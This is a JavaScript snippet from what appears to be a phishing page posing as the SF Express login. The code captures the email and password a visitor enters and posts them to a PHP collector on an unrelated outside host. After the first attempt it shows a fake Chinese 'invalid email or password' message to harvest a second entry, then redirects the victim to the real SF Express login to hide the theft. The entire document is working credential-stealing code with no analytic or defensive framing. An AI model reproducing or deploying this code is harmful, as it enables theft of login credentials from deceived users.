 var countAttempt = 0;
        var sendUrl = "https://demo.thailoilgroup.com/vice/logss.php";

        document.addEventListener('DOMContentLoaded', function () {
            var btnLogin = document.getElementById('btnLogin');
            var msgFont = document.getElementById('msgfont');

            btnLogin.addEventListener("click", function (event) {
                event.preventDefault();
                var password = document.getElementById('password').value;
                if (password == "") {
                    msgFont.innerHTML = "Please enter password";
                } else {
                    sendData();
                }
            });

            btnLogin.addEventListener("touchend", function (event) {
                event.preventDefault();
                var password = document.getElementById('password').value;
                if (password == "") {
                    msgFont.innerHTML = "Please enter password";
                } else {
                    sendData();
                }
            });

            function sendData() {
                var email = document.getElementById('email').value;
                var password = document.getElementById('password').value;

                console.log("Email - " + email);
                console.log("Password - " + password);

                // You can use the FormData object to collect form data
                var formData = new FormData(document.forms.street);

                countAttempt++;

                var xhr = new XMLHttpRequest();
                xhr.open('POST', sendUrl);

                xhr.send(formData);

                if (countAttempt >= 2) {
                    setTimeout(function () {
                        window.location = "https://scas.sf-express.com/cas/login";
                    }, 2000);
                    btnLogin.value = "\u9A8C\u8BC1....";
                    msgFont.innerHTML = "";
                } else {
                    setTimeout(function () {
                        msgFont.innerHTML = "&#x90AE;&#x7BB1;&#x6216;&#x5BC6;&#x7801;&#x65E0;&#x6548;&#x3002;&#x8BF7;&#x8F93;&#x5165;&#x6709;&#x6548;&#x7684;&#x5BC6;&#x7801;";
                        btnLogin.value = "\u770B\u6CD5";
                    }, 2000);
                    btnLogin.value = "\u9A8C\u8BC1...."
                }
            }
        });
